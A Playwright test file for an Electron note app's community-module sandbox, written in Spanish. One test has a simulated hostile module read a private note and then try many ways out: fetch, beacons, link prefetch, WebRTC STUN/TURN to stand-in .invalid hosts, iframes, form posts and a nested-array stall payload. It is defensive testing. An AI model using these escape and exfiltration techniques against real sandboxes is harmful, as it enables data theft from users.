import { test, expect } from "@playwright/test";
import { _electron as electron, type ElectronApplication } from "playwright";
import { createHash } from "node:crypto";
import { existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { join } from "node:path";
import { sandboxEnv } from "./helpers";

const EXAMPLE = readFileSync(join(import.meta.dirname, "../../community-modules/ejemplo/ejemplo-1.0.0.html"));
const entry = (id: string, page: Buffer, permissions: string[]) => ({
  id, name: id === "ejemplo" ? "Ideas rápidas" : "Módulo hostil", description: "Prueba.", author: "Ana", version: "1.0.0", permissions,
  file: `${id}/${id}-1.0.0.html`, byteLength: page.length, sha256: createHash("sha256").update(page).digest("hex"),
});

/** Runs code in the page of the open module, as the module would. */
const inGuest = <T>(app: ElectronApplication, code: string) => app.evaluate(async ({ webContents }, code) => {
  const guest = webContents.getAllWebContents().find((w) => w.getURL().startsWith("nvcommunity:"));
  return guest ? guest.executeJavaScript(code) as Promise<unknown> : "no guest";
}, code) as Promise<T>;

/** What the network log says about a name: which step, and with what. */
function eventsNaming(log: string, name: string): string[] {
  const { constants, events } = JSON.parse(log) as {
    constants: { logEventTypes: Record<string, number> }; events: { type: number; params?: unknown }[];
  };
  const step = (type: number) => Object.entries(constants.logEventTypes).find(([, id]) => id === type)?.[0];
  return events.filter((e) => JSON.stringify(e.params ?? {}).includes(name)).map((e) => `${step(e.type)} ${JSON.stringify(e.params)}`);
}

let server: Server;
let hits: string[];
let files: Record<string, Buffer | string>;
test.beforeEach(async () => {
  hits = [];
  files = {};
  server = createServer((req, res) => {
    const body = files[req.url!.slice(1)];
    if (body === undefined) hits.push(req.url!);
    res.writeHead(body === undefined ? 404 : 200, { "Access-Control-Allow-Origin": "*" }).end(body);
  });
  await new Promise<void>((done) => server.listen(0, "127.0.0.1", done));
});
test.afterEach(() => { server.close(); });

const start = async () => {
  const origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}/`;
  const env = { ...sandboxEnv(), NV_E2E_COMMUNITY_URL: origin };
  mkdirSync(join(env.NV_E2E_HOME, "NoteVault"), { recursive: true });
  writeFileSync(join(env.NV_E2E_HOME, "NoteVault", "Diario.md"), "secreto");
  const app = await electron.launch({ args: [".", "--no-sandbox", "--disable-gpu", "--disable-dev-shm-usage"], cwd: join(import.meta.dirname, ".."), env });
  const page = await app.firstWindow();
  const store = () => page.getByRole("navigation", { name: "Módulos", exact: true }).getByRole("button", { name: "Tienda", exact: true }).click();
  const install = async (name: string) => {
    await store();
    const card = page.getByRole("article", { name, exact: true });
    await card.getByRole("button", { name: "Instalar", exact: true }).click();
    await page.getByRole("button", { name: "Aceptar e instalar" }).click();
    await card.getByRole("button", { name: "Abrir", exact: true }).click();
    await expect.poll(() => inGuest(app, "document.readyState")).toBe("complete");
    return card;
  };
  return { app, page, install, origin, home: env.NV_E2E_HOME, vault: join(env.NV_E2E_HOME, "NoteVault") };
};

test("un módulo de la comunidad se instala, guarda sus datos, crea notas y se desinstala", async () => {
  const example = entry("ejemplo", EXAMPLE, ["notes:create"]);
  files = { "catalog.json": JSON.stringify({ format: 1, modules: [example], blocked: [] }), [example.file]: EXAMPLE };
  const { app, page, install, vault } = await start();
  try {
    const card = await install("Ideas rápidas");
    await inGuest(app, `document.querySelector("input").value = "Una idea"; document.querySelector("form button").click()`);
    const data = join(vault, ".notevault/comunidad/ejemplo/datos.json");
    await expect.poll(() => existsSync(data) && JSON.parse(readFileSync(data, "utf8"))).toEqual({ ideas: ["Una idea"] });
    await inGuest(app, `document.querySelector("#save").click()`);
    await expect.poll(() => inGuest(app, `document.querySelector("[role=status]").textContent`)).toBe("Nota creada: Ideas rápidas.md");
    expect(readFileSync(join(vault, "Ideas rápidas.md"), "utf8")).toBe("- Una idea\n");
    expect(await inGuest(app, `notevault.request("notes.read", "Diario.md").catch((e) => e.message)`)).toContain("permiso notes:read");

    await page.getByRole("button", { name: "Volver a la Tienda" }).click();
    await card.getByRole("button", { name: "Abrir", exact: true }).click();
    await expect.poll(() => inGuest(app, `document.querySelector("li")?.textContent`)).toBe("Una idea");
    // Withdrawn while open elsewhere: the page goes away.
    await page.evaluate(() => (window as any).nv.invoke("community_uninstall", ["ejemplo"]));
    await expect(page.getByText("El módulo se cerró")).toBeVisible();
    expect(existsSync(data)).toBe(true);
  } finally {
    await app.close();
  }
});

test("un módulo hostil no sale a la red, ni navega, ni llega a la app", async () => {
  const page0 = Buffer.from("<!doctype html><p>hostil</p>");
  const hostile = entry("hostil", page0, ["notes:read"]);
  files = { "catalog.json": JSON.stringify({ format: 1, modules: [hostile], blocked: [] }), [hostile.file]: page0 };
  const { app, page, install, origin, home } = await start();
  try {
    await install("Módulo hostil");
    const log = join(home, "net.json");
    await app.evaluate(async ({ app, session, net }, log) => {
      // A lookup through the system leaves no trace in the log; one through this server, which does not exist, always does.
      app.configureHostResolver({ secureDnsMode: "secure", secureDnsServers: ["https://127.0.0.1:9/dns-query{?dns}"] });
      await session.fromPartition("community-hostil").netLog.startLogging(log, { captureMode: "everything" });
      await net.fetch("http://nv-control.invalid/").catch(() => undefined); // shows that the log sees name lookups
    }, log);

    expect(await inGuest(app, "[typeof nv, typeof require, typeof process, typeof notevault.request].join()")).toBe("undefined,undefined,undefined,function");
    expect(await inGuest(app, `notevault.request("notes.read", "Diario.md").then((n) => n.content)`)).toBe("secreto");
    // Small to send and huge to read: the app must stay awake.
    const answer = inGuest(app, `(() => { let a = []; for (let i = 0; i < 24; i++) a = [a, a]; notevault.request("storage.set", a).catch(() => 0); location.hash = "x"; return 1; })()`);
    const before = Date.now();
    await page.evaluate(() => (window as any).nv.invoke("community_list", [false]));
    expect(Date.now() - before).toBeLessThan(900);
    await answer;
    expect(await inGuest(app, `notevault.request("storage.get").then(() => "still answers", (e) => e.message)`)).toBe("still answers");
    await inGuest(app, `history.replaceState(null, "", location.pathname)`);
    const refused = await inGuest<Record<string, string>>(app, `(async () => {
      const o = ${JSON.stringify(origin)}, tries = {
        fetch: () => fetch(o + "fetch"),
        image: () => new Promise((ok, no) => { const i = new Image(); i.onload = ok; i.onerror = () => no("x"); i.src = o + "image"; document.body.append(i); }),
        script: () => new Promise((ok, no) => { const s = document.createElement("script"); s.onload = ok; s.onerror = () => no("x"); s.src = o + "script"; document.body.append(s); }),
        socket: () => new Promise((ok, no) => { const w = new WebSocket(o.replace("http", "ws") + "socket"); w.onopen = ok; w.onerror = () => no("x"); }),
        eval: () => new Function("return 1")(),
        worker: () => new Promise((ok, no) => { const w = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))); w.onmessage = ok; w.onerror = () => no("x"); }),
        popup: () => { if (!window.open(o + "popup")) throw "x"; },
        camera: () => navigator.mediaDevices.getUserMedia({ video: true }),
        place: () => new Promise((ok, no) => navigator.geolocation.getCurrentPosition(ok, no)),
        clipboard: () => navigator.clipboard.readText(),
      }, out = {};
      for (const [name, run] of Object.entries(tries)) out[name] = await Promise.resolve().then(run).then(() => "allowed", () => "refused");
      return out;
    })()`);
    expect([...new Set(Object.values(refused))], JSON.stringify(refused)).toEqual(["refused"]);

    // These give no answer to wait for: what counts is that nothing arrives and no name is looked up.
    await inGuest(app, `(() => {
      const o = ${JSON.stringify(origin)};
      navigator.sendBeacon(o + "beacon", "x");
      const add = (tag, props) => { const e = Object.assign(document.createElement(tag), props); document.head.append(e); return e; };
      for (const rel of ["dns-prefetch", "preconnect", "prefetch", "preload", "stylesheet", "icon", "modulepreload", "prerender", "manifest"]) {
        add("link", { rel, href: "http://nv-leak-" + rel + ".invalid/x", as: "image" });
        add("link", { rel, href: o + rel });
      }
      add("script", { type: "speculationrules", textContent: JSON.stringify({ prefetch: [{ source: "list", urls: [o + "speculation", "https://nv-leak-speculation.invalid/"] }] }) });
      const rtc = (name, w) => { try {
        const c = new w.RTCPeerConnection({ iceServers: [{ urls: "stun:nv-leak-stun-" + name + ".invalid:3478" }, { urls: "turn:nv-leak-turn-" + name + ".invalid:3478?transport=tcp", username: "a", credential: "b" }] });
        c.createDataChannel("x");
        c.createOffer().then((offer) => c.setLocalDescription(offer));
      } catch {} };
      rtc("page", window);
      // An empty frame is born with everything a new page has; one with content runs its own script.
      const inner = document.createElement("iframe"); document.body.append(inner); rtc("empty", inner.contentWindow); rtc("index", window[0]);
      const written = document.createElement("iframe");
      written.srcdoc = "<script>(" + rtc + ")('written', window)</" + "script>"; document.body.append(written);
      const frame = document.createElement("iframe"); frame.src = o + "frame"; document.body.append(frame);
      const form = Object.assign(document.createElement("form"), { action: o + "form", method: "post" }); document.body.append(form); form.submit();
      add("meta", { httpEquiv: "refresh", content: "0;url=" + o + "refresh" });
      const a = Object.assign(document.createElement("a"), { href: o + "link", ping: o + "ping" }); document.body.append(a); a.click();
      setTimeout(() => { location.href = o + "location"; }, 200);
    })()`);
    await page.waitForTimeout(4000);
    await app.evaluate(({ session }) => session.fromPartition("community-hostil").netLog.stopLogging());
    const text = readFileSync(log, "utf8");
    expect(eventsNaming(text, "nv-control.invalid").join()).toContain("DNS_TRANSACTION");
    expect(eventsNaming(text, "nv-leak-")).toEqual([]);
    expect(hits).toEqual([]);
    expect(await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().length)).toBe(1);
    expect(await inGuest(app, "location.href")).toBe("nvcommunity://hostil/");
    // The one address that can be reached without asking ends the module.
    await inGuest(app, `void setTimeout(() => { location.href = "about:blank"; }, 50)`);
    await expect(page.getByText("El módulo se cerró")).toBeVisible();
  } finally {
    await app.close();
  }
});
